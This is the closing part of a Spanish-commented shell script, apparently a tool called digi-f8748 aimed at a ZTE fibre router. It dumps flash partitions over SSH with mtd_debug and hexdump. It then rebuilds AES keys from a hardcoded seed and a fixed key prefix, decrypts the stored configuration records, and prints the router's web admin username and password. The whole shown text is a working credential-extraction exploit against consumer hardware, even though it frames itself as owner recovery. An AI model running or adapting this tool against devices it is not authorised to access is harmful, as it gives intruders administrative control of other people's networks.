count_chunks() { # $1 log: cuantos comandos hexdump hubo
  N=$(grep -c "hexdump" "$1" 2>/dev/null)
  echo "${N:-0}"
}

all_hex() { # $1 log: todo el hex de todos los hexdumps, en orden
  awk '
    /hexdump/ { on=1; next }
    /^\/ #/ || /mtd_debug/ { on=0 }
    on {print}' "$1" |
    grep -viE 'copied|access denied|busybox' |
    tr -cd '0-9a-fA-F'
}

get_paramtag() {
  TRY=1
  while [ $TRY -le 3 ]; do
    : >"$T/cmds2"
    printf 'wc -c /tagparam/paramtag\n' >>"$T/cmds2"
    printf '%s\n' "hexdump -ve '16/1 \"%02x\" \"\\n\"' /tagparam/paramtag" >>"$T/cmds2"
    ssh_try "$T/cmds2" "$T/s2.log" || true
    PT=$(filter_chunk 1 "$T/s2.log")
    DEC4=$(printf '%s' "${PT:0:8}" | xxd -r -p 2>/dev/null)
    if [ ${#PT} -ge 128 ] && [ "$DEC4" = "TAGH" ]; then
      log "[+] paramtag: $((${#PT} / 2)) bytes via /tagparam/paramtag (intento $TRY)"
      break
    fi
    PT=""
    TRY=$((TRY + 1))
    sleep 2
  done
  PTLEN=${#PT}
  if [ "$PTLEN" -lt 128 ] || [ "$(printf '%s' "${PT:0:8}" | xxd -r -p 2>/dev/null)" != "TAGH" ]; then
    PT=""
    : >"$T/cmds2"
    for dev in $PARAM_DEVICES; do
      for size in 2048 4096 8192 16384; do
        printf "mtd_debug read %s 0 %s /var/tmp/digi_pt.bin\n" "$dev" "$size" >>"$T/cmds2"
        printf '%s\n' "hexdump -ve '16/1 \"%02x\" \"\\n\"' /var/tmp/digi_pt.bin" >>"$T/cmds2"
      done
    done
    ssh_try "$T/cmds2" "$T/s2.log" || true
    N=$(count_chunks "$T/s2.log")
    i=1
    while [ $i -le "$N" ]; do
      C=$(filter_chunk "$i" "$T/s2.log")
      HX=$(printf '%s' "${C:0:8}")
      DEC=$(printf '%s' "$HX" | xxd -r -p 2>/dev/null)
      if [ "$DEC" = "TAGH" ] && [ ${#C} -ge 128 ]; then
        PT="$C"; break
      fi
      IDX=$(printf '%s' "$C" | grep -abo '54414748' | head -1 | cut -d: -f1)
      if [ -n "$IDX" ] && [ $((${#C} - IDX)) -ge 128 ]; then
        PT="${C:$IDX}"; break
      fi
      i=$((i + 1))
    done
  fi
  if [ -n "${PT:-}" ]; then
    printf '%s' "$PT" | xxd -r -p >"$OUTDIR/paramtag.bin" 2>/dev/null
    log "[+] paramtag: $(wc -c <"$OUTDIR/paramtag.bin" | tr -d ' ') bytes"
  else
    log "[!] paramtag no encontrado"
  fi
}

get_hardcode() {
  HEXALL="$T/flash.hex"
  : >"$HEXALL"
  CHUNK=8192
  for dev in $DUMP_DEVICES; do
    : >"$T/cmds3"
    printf "mtd_debug read %s 0 16 /var/tmp/digi_p.bin\n" "$dev" >>"$T/cmds3"
    ssh_try "$T/cmds3" "$T/probe.log" || true
    grep -q -i copied "$T/probe.log" || {
      log "[*] $dev no legible, saltando"; continue
    }
    log "[*] ventanas de flash en $dev (chunk=$CHUNK)..."
    : >"$T/cmds3"
    for off in 9961472 10223616 10485760 10747904 11010048 9437184 9699328 11272192 11534336 8388608 8912896; do
      n=$((262144 / CHUNK))
      i=0
      while [ $i -lt $n ]; do
        o=$((off + i * CHUNK))
        printf "mtd_debug read %s %s %s /var/tmp/digi.bin\n" "$dev" "$o" "$CHUNK" >>"$T/cmds3"
        printf '%s\n' "hexdump -ve '16/1 \"%02x\" \"\\n\"' /var/tmp/digi.bin" >>"$T/cmds3"
        i=$((i + 1))
      done
    done
    ssh_try "$T/cmds3" "$T/s3.log" || true
    printf '%s' "$(all_hex "$T/s3.log")" >>"$HEXALL"
    log "[*] flash descargada: $(wc -c <"$HEXALL" | tr -d ' ') caracteres hex"
    xxd -r -p "$HEXALL" >"$T/flash.bin" 2>/dev/null
    # seed: 48-120 hex chars + version vN.N
    SEED=$(grep -aoE '[0-9a-fA-F]{48,120}v[0-9]+\.[0-9]+' "$T/flash.bin" | head -1)
    [ -z "$SEED" ] && SEED=$(grep -aoE '[[:print:]]{64,160}v[0-9]+\.[0-9]+' "$T/flash.bin" | head -1)
    # oss: contenedor zlib tras marcador ZTE
    OSS=$(python3 - "$T/flash.bin" <<'PYEOF' 2>/dev/null
import sys, zlib
blob = open(sys.argv[1], 'rb').read()
j = blob.find(b'oss')
while j != -1:
    for start in (max(0, j-32), j):
        area = blob[start:start+16416]
        di = area.find(b'\x85\x19\x02\xe0')
        if di == -1: continue
        rec = area[di:]
        for zi in range(0, min(300, len(rec)-2)):
            if rec[zi] == 0x78 and rec[zi+1] in (1, 0x5e, 0x9c, 0xda):
                for end in (2048, 4096, 8192, 16384, len(rec)):
                    try: plain = zlib.decompress(rec[zi:end])
                    except Exception: continue
                    if plain.startswith(b'\x01\x02\x03\x04'):
                        open('/tmp/digi_oss.bin','wb').write(plain); sys.exit(0)
    j = blob.find(b'oss', j+1)
sys.exit(1)
PYEOF
    )
    if [ -n "$SEED" ]; then
      printf '%s\n' "$SEED" >"$OUTDIR/hardcode.seed"
      log "[+] seed encontrada"
    fi
    if [ -s /tmp/digi_oss.bin ]; then
      cp /tmp/digi_oss.bin "$OUTDIR/oss.bin"
      log "[+] oss encontrado ($(wc -c <"$OUTDIR/oss.bin" | tr -d ' ') bytes)"
    fi
    if [ -n "$SEED" ] && [ -s "$OUTDIR/oss.bin" ]; then return 0; fi
    log "[*] seed+oss incompletos en $dev; probando siguiente dispositivo..."
  done
}

summarize() {
  for f in hardcode.seed oss.bin paramtag.bin boardtype.txt; do
    [ -s "$OUTDIR/$f" ] && log "    $f: $(wc -c <"$OUTDIR/$f" | tr -d ' ') bytes"
  done
}

# ------------------------------ cripto offline -------------------------------
sha_hex() { printf '%s' "$1" | openssl dgst -sha256 -r | awk '{print $1}'; }

cmd_decrypt() {
  [ -d "$OUTDIR" ] || die "no existe $OUTDIR — ejecuta dump antes"
  SEEDF="$OUTDIR/hardcode.seed"
  OSSF="$OUTDIR/oss.bin"
  PTF="$OUTDIR/paramtag.bin"
  [ -s "$SEEDF" ] && [ -s "$OSSF" ] || die "faltan seed/oss en $OUTDIR (dump incompleto)"
  [ -s "$PTF" ] || PTF="" # paramtag opcional: hardcode lleva las creds de fabrica
  VID=""
  [ -s "$OUTDIR/boardtype.txt" ] && VID=$(sed -n 's/.*vid *: *\([0-9][0-9]*\).*/\1/p' "$OUTDIR/boardtype.txt" | head -1)
  VID="${VID:-${VVID:-$DEFAULT_VID}}"
  log "[*] board vid: $VID"

  # --- seed -> key/iv (hardcode AES) ---
  LINE=$(head -1 "$SEEDF" | tr -d '\r\n')
  [ ${#LINE} -ge 64 ] || die "seed demasiado corta"
  KPF="$T/kp.bin"
  IPF="$T/iv.bin"
  : >"$KPF"
  : >"$IPF"
  i=0
  while [ $i -lt 64 ]; do
    CH="${LINE:$i:1}"
    CODE=$(printf '%d' "'$CH")
    if [ $i -ge 47 ] && [ $i -le 62 ]; then
      printf "\\x$(printf '%02x' $(((CODE + 2) % 256)))" >>"$KPF"
    fi
    if [ $i -ge 2 ] && [ $i -le 33 ]; then
      printf "\\x$(printf '%02x' $(((CODE + 3) % 256)))" >>"$IPF"
    fi
    i=$((i + 1))
  done
  {
    cat "$KPF"
    printf '%s' "${LINE:64}"
  } >"$T/kstr.bin"
  head -c 32 "$T/kstr.bin" >"$T/kstr32.bin"
  HK=$(openssl dgst -sha256 -r <"$T/kstr32.bin" | awk '{print $1}')
  HIV=$(openssl dgst -sha256 -r <"$IPF" | awk '{print $1}')
  HIV=${HIV:0:32}
  log "[*] hardcode key=${HK:0:16}... iv=${HIV:0:16}..."

  # --- descifrar contenedor oss ---
  CLEN_HEX=$(xxd -p -s 64 -l 4 "$OSSF" | tr -d '\n')
  CLEN=$((16#${CLEN_HEX:6:2}${CLEN_HEX:4:2}${CLEN_HEX:2:2}${CLEN_HEX:0:2}))
  dd if="$OSSF" of="$T/oss_ct.bin" bs=1 skip=72 count=$CLEN 2>/dev/null
  openssl enc -d -aes-256-cbc -K "$HK" -iv "$HIV" -nopad -in "$T/oss_ct.bin" -out "$T/oss_pt.bin" 2>/dev/null ||
    die "fallo descifrando oss (seed incorrecta?)"
  # PKCS unpad + catalogo
  CATALOG=$(python3 - "$T/oss_pt.bin" <<'PYEOF' 2>/dev/null
import sys
d = open(sys.argv[1], 'rb').read()
n = d[-1]
if 1 <= n <= 16 and d.endswith(bytes([n]) * n): d = d[:-n]
sys.stdout.write(d.decode('utf-8', 'replace'))
PYEOF
  )
  USER_OSS=$(printf '%s\n' "$CATALOG" | sed -n "s/^$HC_USER_KEY=//p" | head -1)
  PASS_OSS=$(printf '%s\n' "$CATALOG" | sed -n "s/^$HC_PASS_KEY=//p" | head -1)

  # --- paramtag (si existe) ---
  # AES-256-CBC: clave = sha256(material) completa, IV = primeros 16 bytes;
  # material = ("zx279132" + vid + keyhex)[:32]; el valor es un hex-string
  MAT="${PARAMTAG_PREFIX}${VID}${PARAMTAG_KEYHEX}"
  MAT="${MAT:0:32}"
  DIG=$(printf '%s' "$MAT" | openssl dgst -sha256 -r | awk '{print $1}')
  PK=${DIG:0:64}
  PIV=${DIG:0:32}
  USER_TAG=""
  PASS_TAG=""
  POS=20
  SZ=0
  [ -n "$PTF" ] && SZ=$(wc -c <"$PTF" | tr -d ' ')
  while [ $((POS + 10)) -le $SZ ]; do
    PID_HEX=$(dd if="$PTF" bs=1 skip=$POS count=2 2>/dev/null | xxd -p | tr -d '\n')
    LN_HEX=$(dd if="$PTF" bs=1 skip=$((POS + 4)) count=2 2>/dev/null | xxd -p | tr -d '\n')
    F6_HEX=$(dd if="$PTF" bs=1 skip=$((POS + 6)) count=2 2>/dev/null | xxd -p | tr -d '\n')
    F8_HEX=$(dd if="$PTF" bs=1 skip=$((POS + 8)) count=2 2>/dev/null | xxd -p | tr -d '\n')
    PID=$((16#${LN_HEX:0:0}${PID_HEX:2:2}${PID_HEX:0:2}))
    LN=$((16#${LN_HEX:2:2}${LN_HEX:0:2}))
    F6=$((16#${F6_HEX:2:2}${F6_HEX:0:2}))
    F8=$((16#${F8_HEX:2:2}${F8_HEX:0:2}))
    if [ "$LN" -lt 0 ] || [ "$LN" -gt 4096 ]; then break; fi
    NPOS=$(((POS + LN + 9) & ~3))
    if [ "$F6" -eq 0 ] && [ "$F8" -eq 1 ]; then
      CLEN=$((LN - LN % 16))
      [ "$CLEN" -ge 16 ] && dd if="$PTF" of="$T/rec.bin" bs=1 skip=$((POS + 10)) count=$CLEN 2>/dev/null
      DEC=$(openssl enc -d -aes-256-cbc -K "$PK" -iv "$PIV" -nopad -in "$T/rec.bin" 2>/dev/null | head -c 4096)
      # quita PKCS + NULs + corta en primer no-hex
      VAL=$(printf '%s' "$DEC" | python3 -c '
import sys
d = sys.stdin.buffer.read()
n = d[-1] if d else 0
if 1 <= n <= 16 and d.endswith(bytes([n]) * n): d = d[:-n]
if b"\x00" in d: d = d[:d.find(b"\x00")]
hs = []
for b in d:
    c = chr(b)
    if c in "0123456789abcdefABCDEF": hs.append(c)
    else: break
s = "".join(hs)
sys.stdout.write(bytes.fromhex(s[:len(s)//2*2]).decode("utf-8", "replace") if len(s) >= 2 else d.decode("utf-8", "replace"))
' 2>/dev/null)
      case $PID in
      1538) USER_TAG="$VAL" ;;
      1794) PASS_TAG="$VAL" ;;
      esac
    fi
    POS=$NPOS
  done

  USERNAME="${USER_TAG:-$USER_OSS}"
  PASSWORD="${PASS_TAG:-$PASS_OSS}"
  [ -n "$USERNAME" ] && [ -n "$PASSWORD" ] || die "credenciales incompletas (tag602=${USER_TAG:+si}${USER_TAG:-no} tag702=${PASS_TAG:+si}${PASS_TAG:-no} oss_user=${USER_OSS:+si}${USER_OSS:-no} oss_pass=${PASS_OSS:+si}${PASS_OSS:-no})"
  USRC="hardcode:$HC_USER_KEY"
  [ -n "$USER_TAG" ] && USRC="paramtag:0x602"
  PSRC="hardcode:$HC_PASS_KEY"
  [ -n "$PASS_TAG" ] && PSRC="paramtag:0x702"
  log "== Credenciales del admin web =="
  log "  usuario: $USERNAME  ($USRC)"
  log "  password: $PASSWORD  ($PSRC)"
}

cmd_recover() {
  cmd_dump
  cmd_decrypt
  if [ -n "${USERNAME:-}" ]; then
    log "[*] confirmando login web..."
    if curl -s -m 15 -A Mozilla/5.0 "http://$HOST/?_type=loginData&_tag=login_entry" >/dev/null; then
      VUSER="$USERNAME"
      VPASS="$PASSWORD"
      cmd_verify || true
    fi
  fi
  log "[✓] listo. Cambia la contraseña del admin y desactiva el acceso remoto WAN."
}

# --------------------------------- dispatcher --------------------------------
banner
log "        digi-f8748 v$VERSION — $(date '+%Y-%m-%d %H:%M')"
log "        $TAGLINE"
case "$CMD" in
info) cmd_info ;;
handshake) cmd_handshake ;;
probe) cmd_probe ;;
wifi) cmd_wifi ;;
devices) cmd_devices ;;
arm) cmd_arm ;;
dump) cmd_dump ;;
decrypt) cmd_decrypt ;;
verify) cmd_verify ;;
disarm) cmd_disarm ;;
recover) cmd_recover ;;
*) die "comando desconocido: $CMD" ;;
esac
